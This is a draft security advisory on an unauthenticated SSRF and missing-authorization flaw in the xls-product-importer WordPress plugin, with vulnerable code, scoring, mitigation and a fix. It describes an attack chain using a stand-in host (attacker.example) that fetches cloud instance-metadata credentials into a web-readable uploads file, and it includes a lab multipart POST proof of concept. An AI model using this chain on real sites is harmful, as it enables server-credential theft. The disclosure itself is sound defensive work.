# Security Advisory — Unauthenticated Server-Side Request Forgery (with response exfiltration) in xls-product-importer

**Internal ID:** RS-ADV-2026-021
**CVE:** pending (not assigned)
**Status:** draft for disclosure

---

## 1. Executive summary

The **xls-product-importer** WordPress plugin registers its import handler on the WordPress `init`
action with **no authentication, capability, or nonce check**, so it runs for **anonymous**
requests. The handler parses an attacker-supplied XLS file and, for each row, passes a cell value
(column F, the "product URL") to two chained server-side `curl` fetches with no SSRF protection. The
second fetch writes the retrieved response into a **web-accessible** file under
`wp-content/uploads/`. An unauthenticated attacker can therefore make the server request arbitrary
internal URLs — including cloud instance-metadata endpoints — and **read the response back** from the
saved uploads file, turning a blind SSRF into full internal-content / credential exfiltration. The
same unauthenticated handler also creates and publishes posts (missing authorization).

---

## 2. Affected products

- **Product:** xls-product-importer (tazimete/xls-product-importer)
- **Analyzed version:** `master` @ commit `03b838c` (2016-05-06; no tagged releases)
- **Component:** `index.php` — `receive_file_and_create_post()` (hooked on `init`) and `generate_attachment_url()`; `loadhtml/loadHTML.class.php` — `get_document()`
- **Endpoint:** `POST` to any WordPress URL with the fields `xlspi-file-uploader-submit` and the file `xlspi-file-uploader` (processed on the `init` action)
- **Access vector:** network, unauthenticated — https://github.com/tazimete/xls-product-importer

**Unaffected products/versions:** not assessed. The analysis was limited to the version above.

---

## 3. Vulnerability description

The import handler is registered on an unauthenticated hook and performs unprotected server-side
requests:

```php
// index.php
add_action('init', 'receive_file_and_create_post');   // runs on EVERY request, including anonymous

function receive_file_and_create_post(){
    if(isset($_POST['xlspi-file-uploader-submit']) && isset($_FILES)){   // no auth, no nonce, no capability
        // ...
        $objPHPExcel = $objReader->load($_FILES['xlspi-file-uploader']['tmp_name']);
        // for each row:
        $product_url = trim($rowData[0][5]);          // attacker-controlled (XLS column F)
        // ...
        generate_attachment_url($product_url, $last_post_id);
    }
}

function generate_attachment_url($url, $post_id){
    $html = new loadHTML($url);                                        // SSRF #1 (curl $url)
    $image_url = $html->get_image_by_id('oucProductPictureViewer_imgProductFrame'); // attacker controls the fetched HTML
    // ...
    $fp = fopen($file, 'w+');                                          // wp-content/uploads/product_image-<post_id>.jpg
    $ch = curl_init($image_url);                                       // SSRF #2 (curl $image_url)
    curl_setopt($ch, CURLOPT_FILE, $fp);                              // response written to the web-accessible file
    curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
    curl_exec($ch);
}

// loadhtml/loadHTML.class.php
private static function get_document($url){
    $request = curl_init();
    curl_setopt_array($request, array(
        CURLOPT_URL => $url,                 // no scheme allow-list, no private-IP/loopback block
        CURLOPT_RETURNTRANSFER => TRUE,
        CURLOPT_FOLLOWLOCATION => TRUE,
        CURLOPT_MAXREDIRS => 10,
    ));
    $response = curl_exec($request);         // SSRF #1 sink
    // ... parsed as HTML; <img> src extracted
}
```

- **Source:** `$_FILES['xlspi-file-uploader']` (attacker-uploaded XLS). Per row, column F (`$rowData[0][5]`) becomes `$product_url`. The `src` of an `<img id="oucProductPictureViewer_imgProductFrame">` in the HTML returned from `$product_url` becomes `$image_url` — also attacker-controlled, because the attacker controls the server that `$product_url` points to.
- **Sinks:**
  - `loadHTML::get_document()`: `curl_init()` with `CURLOPT_URL => $product_url` and `curl_exec()` (SSRF #1).
  - `generate_attachment_url()`: `curl_init($image_url)` with `CURLOPT_FILE` pointing at `wp-content/uploads/product_image-<post_id>.jpg` and `curl_exec()` (SSRF #2). The response body is written to that file.
- **Missing controls:**
  - **No authorization:** the handler is on the `init` action and checks only `isset($_POST['xlspi-file-uploader-submit'])` — no `current_user_can()`, no `is_admin()`, no `wp_verify_nonce()` / `check_admin_referer()`.
  - **No SSRF protection:** no URL scheme allow-list (`http`/`https` only), no block of loopback / link-local / RFC-1918 / `169.254.169.254` destinations; the code uses raw `curl`, not `wp_safe_remote_get()`. `CURLOPT_FOLLOWLOCATION` is enabled (redirect-based filter bypass / pivoting).
  - **Response exfiltration:** SSRF #2 stores the fetched bytes in a predictable, web-accessible uploads path, so even a "blind" internal fetch becomes readable by the attacker.
- **Relevant observation (secondary):** the same unauthenticated handler calls `wp_insert_post()` / `wp_update_post()` with `post_status => 'publish'`, `post_author => 1`, and `post_type => $_POST['xlspi-selected-post']`, i.e. **unauthenticated creation/update of published posts** (CWE-862).

**Required conditions:** network access to any page of a WordPress site with the plugin active. No authentication, no user interaction.

---

## 4. Impact (C/I/A)

- **Confidentiality (High):** the server fetches arbitrary attacker-chosen internal URLs; via SSRF #2 the response is saved to a web-accessible uploads file, allowing retrieval of internal-only service responses and **cloud instance metadata / credentials** (e.g. `http://169.254.169.254/latest/meta-data/...`).
- **Integrity (Low):** the handler writes attacker-influenced files into `uploads/` and creates/updates published posts without authorization.
- **Availability (None assessed):** not a direct, reliable consequence (long `curl` timeouts could aid internal request flooding, but that is not the primary impact).

---

## 5. Classification

- **CWE:** CWE-918 — Server-Side Request Forgery (SSRF); additional: CWE-862 — Missing Authorization
- **CAPEC:** CAPEC-664 — Server-Side Request Forgery
- **CVSS v3.1 (base):** **9.9 (Critical)**
  `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:L/A:N`
  - *Scoring note:* Scope is **Changed** because the vulnerable WordPress component is used to reach and read other systems (internal network, cloud metadata). Where a specific deployment does not expose the saved uploads file to the attacker (blind SSRF only), a stricter reading is `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:L/A:N` (8.2, High). CVSS reflects the defect, not the plugin's (very small) install base — see §14.

---

## 6. Exploitation scenario

An unauthenticated attacker crafts an `.xls` file whose column F (per row) is
`http://attacker.example/evil.html`, and hosts `evil.html` containing
`<img id="oucProductPictureViewer_imgProductFrame" src="http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE">`.
The attacker sends a multipart `POST` to any page of the target site with
`xlspi-file-uploader-submit=1` and the file as `xlspi-file-uploader`. On the `init` hook the plugin:
(1) fetches `evil.html` server-side (SSRF #1); (2) extracts the `img` `src` and fetches the
metadata URL server-side (SSRF #2), writing the response to
`wp-content/uploads/product_image-<post_id>.jpg`. The attacker then downloads that `.jpg` and reads
the internal/metadata response. No credentials were used at any step.

---

## 7. Technical evidence

- **Affected component:** `index.php` (`receive_file_and_create_post` on `init`; `generate_attachment_url`); `loadhtml/loadHTML.class.php` (`get_document`).
- **Data flow:**
  - *Source:* `$_FILES['xlspi-file-uploader']` → XLS column F → `$product_url`; then the `<img>` `src` in the fetched HTML → `$image_url`.
  - *Missing sanitization:* no authorization/nonce on the handler; no scheme/IP allow-list on either `curl`; `FOLLOWLOCATION` enabled.
  - *Sink:* `curl_exec()` on `$product_url` (blind) and on `$image_url` (response written to a web-accessible uploads file).

**7.1. Confirmed by source review**
- `add_action('init', 'receive_file_and_create_post')` registers the handler on an unauthenticated hook; the function body performs no `current_user_can` / `wp_verify_nonce` / `is_admin` check before processing the upload.
- `loadHTML::get_document()` issues `curl_init()`/`curl_exec()` with `CURLOPT_URL => $url` and `CURLOPT_FOLLOWLOCATION => TRUE` and no destination filtering.
- `generate_attachment_url()` issues `curl_init($image_url)` with `CURLOPT_FILE` targeting `wp-content/uploads/product_image-<post_id>.jpg`, writing the fetched response to a web-accessible path.
- The same function reaches `wp_insert_post`/`wp_update_post` (`post_status => 'publish'`) with no authorization.

**7.2. Dynamic validation (benign, pending per-run)**
Not performed in this pass. A benign confirmation in an isolated lab is to point column F at a
lab-controlled listener and observe the inbound server-side request (SSRF #1), then serve an `<img>`
whose `src` is a second lab URL and confirm the response is written to
`uploads/product_image-<id>.jpg` (SSRF #2). No external or third-party hosts are to be targeted.

---

## 8. Proof of concept (PoC)

In an authorized lab only, with attacker and target both controlled:

1. Stand up WordPress with the plugin active.
2. Host `evil.html` on a lab web server:
   `<img id="oucProductPictureViewer_imgProductFrame" src="http://127.0.0.1:9000/lab-marker">`
   (a lab listener, never a third-party host).
3. Build `poc.xls` with a data row whose column F is `http://<lab-attacker>/evil.html`.
4. `POST` it unauthenticated:
   ```http
   POST /?nocache HTTP/1.1
   Host: <target>
   Content-Type: multipart/form-data; boundary=X
   --X
   Content-Disposition: form-data; name="xlspi-file-uploader-submit"
   1
   --X
   Content-Disposition: form-data; name="xlspi-file-uploader"; filename="poc.xls"
   Content-Type: application/vnd.ms-excel
   <poc.xls bytes>
   --X--
   ```
5. **Verification:** the lab listener on `127.0.0.1:9000` records the inbound request (SSRF reached), and `wp-content/uploads/product_image-<id>.jpg` contains the listener's response.

**PoC limitations:** lab only; benign lab targets only (no external/metadata hosts outside the lab); demonstrates the SSRF reach and the exfiltration channel without accessing third-party data.

---

## 9. Reproduction steps

1. Deploy WordPress with xls-product-importer active.
2. From an unauthenticated client, submit the multipart `POST` above with a one-row XLS whose column F is a lab URL you control.
3. Observe the server-side request arrive at the lab URL, and the response saved under `wp-content/uploads/`.
4. Confirm no login/nonce was required.

---

## 10. Mitigation

- Register the handler on an authenticated, capability-gated path (e.g. `admin_post_*` with `current_user_can('manage_options')`) and add and verify a nonce (`wp_verify_nonce` / `check_admin_referer`). Do not process uploads on the public `init` hook.
- Replace raw `curl` with `wp_safe_remote_get()` (which applies WordPress SSRF protections), and additionally enforce an `http`/`https` scheme allow-list and reject loopback, link-local (`169.254.0.0/16`), and RFC-1918 destinations; disable redirect following or re-validate each hop.
- Do not store fetched remote content in a web-accessible location; validate that downloaded data is a real image (`getimagesize`) and store with a random name outside predictable paths.

---

## 11. Fix

```php
// Register behind an authenticated, nonce-checked action instead of init:
add_action('admin_post_xlspi_import', 'receive_file_and_create_post');

function receive_file_and_create_post(){
    if ( ! current_user_can('manage_options') ) wp_die('forbidden');
    check_admin_referer('xlspi_import');                       // CSRF/nonce

    // ... parse XLS ...
    foreach ($rows as $row) {
        $product_url = trim($row[5]);
        $resp = wp_safe_remote_get($product_url, array('redirection' => 0, 'timeout' => 10));
        if (is_wp_error($resp)) continue;                       // SSRF-protected fetch
        // extract image, re-fetch via wp_safe_remote_get, verify getimagesize(), store with random name
    }
}
```

---

## 12. Detection and indicators

- Outbound requests from the PHP worker to internal ranges or `169.254.169.254` shortly after a `POST` carrying `xlspi-file-uploader-submit`.
- Files named `product_image-<n>.jpg` in `wp-content/uploads/` whose content is not a valid image.
- Access-log `POST`s with `xlspi-file-uploader-submit` from unauthenticated sources.

---

## 13. Disclosure timeline

| Date | Event |
|------|-------|
| 2026-12-19 | Source identification, static analysis, CVE-absence check |
| 2026-12-19 | SSRF chain + missing-authorization confirmed by source review |
| 2026-12-19 | Advisory drafting |
| _pending_ | Vendor contact |
| _pending_ | Vendor confirmation |
| _pending_ | Fix availability |
| _pending_ | Public disclosure |

---

## 14. Vendor communication

- **Vendor:** `tazimete` (Md. Rafiqul Islam)
- **Intended channel:** GitHub issue on the project repository (the plugin ships no security.txt or SECURITY.md).
- **Status:** pending opening.

> Footprint note: the project is a single-purpose, very low-popularity GitHub plugin (hard-coded
> references to one specific site, no WordPress.org listing), so real-world exposure is limited. It
> is reported as an original, previously undocumented finding. Additional observations:
> - Unauthenticated post creation/update (`wp_insert_post`/`wp_update_post`, `post_status=publish`) via the same handler (CWE-862).
> - `$_POST['xlspi-selected-post']` is used as the created `post_type` without validation.

---

## 15. Credits

The vulnerability was identified and reported by:

- **Researcher:** Kembolle Amilkar
- **Contact:** contato@kembolle.com.br
- **Profile:** https://github.com/Kembolle

---

## 16. References

- CWE-918: https://cwe.mitre.org/data/definitions/918.html
- CWE-862: https://cwe.mitre.org/data/definitions/862.html
- CAPEC-664: https://capec.mitre.org/data/definitions/664.html
- CVSS v3.1 calculator: https://www.first.org/cvss/calculator/3.1
- WordPress HTTP API (wp_safe_remote_get): https://developer.wordpress.org/reference/functions/wp_safe_remote_get/
- Project: https://github.com/tazimete/xls-product-importer

---

## 17. Revision history

| Version | Date | Change |
|---------|------|--------|
| 1.0 | 2026-12-19 | Initial version (static analysis; SSRF chain + missing authorization) |

---

## 18. Legal notice

This advisory is for **educational and defensive** purposes. Any testing must be performed only in
an authorized, controlled lab environment against hosts the tester owns. It must not be used to
access systems or third-party data without explicit authorization.

---

## 19. Contact

- **Researcher:** Kembolle Amilkar / kembolle.com.br
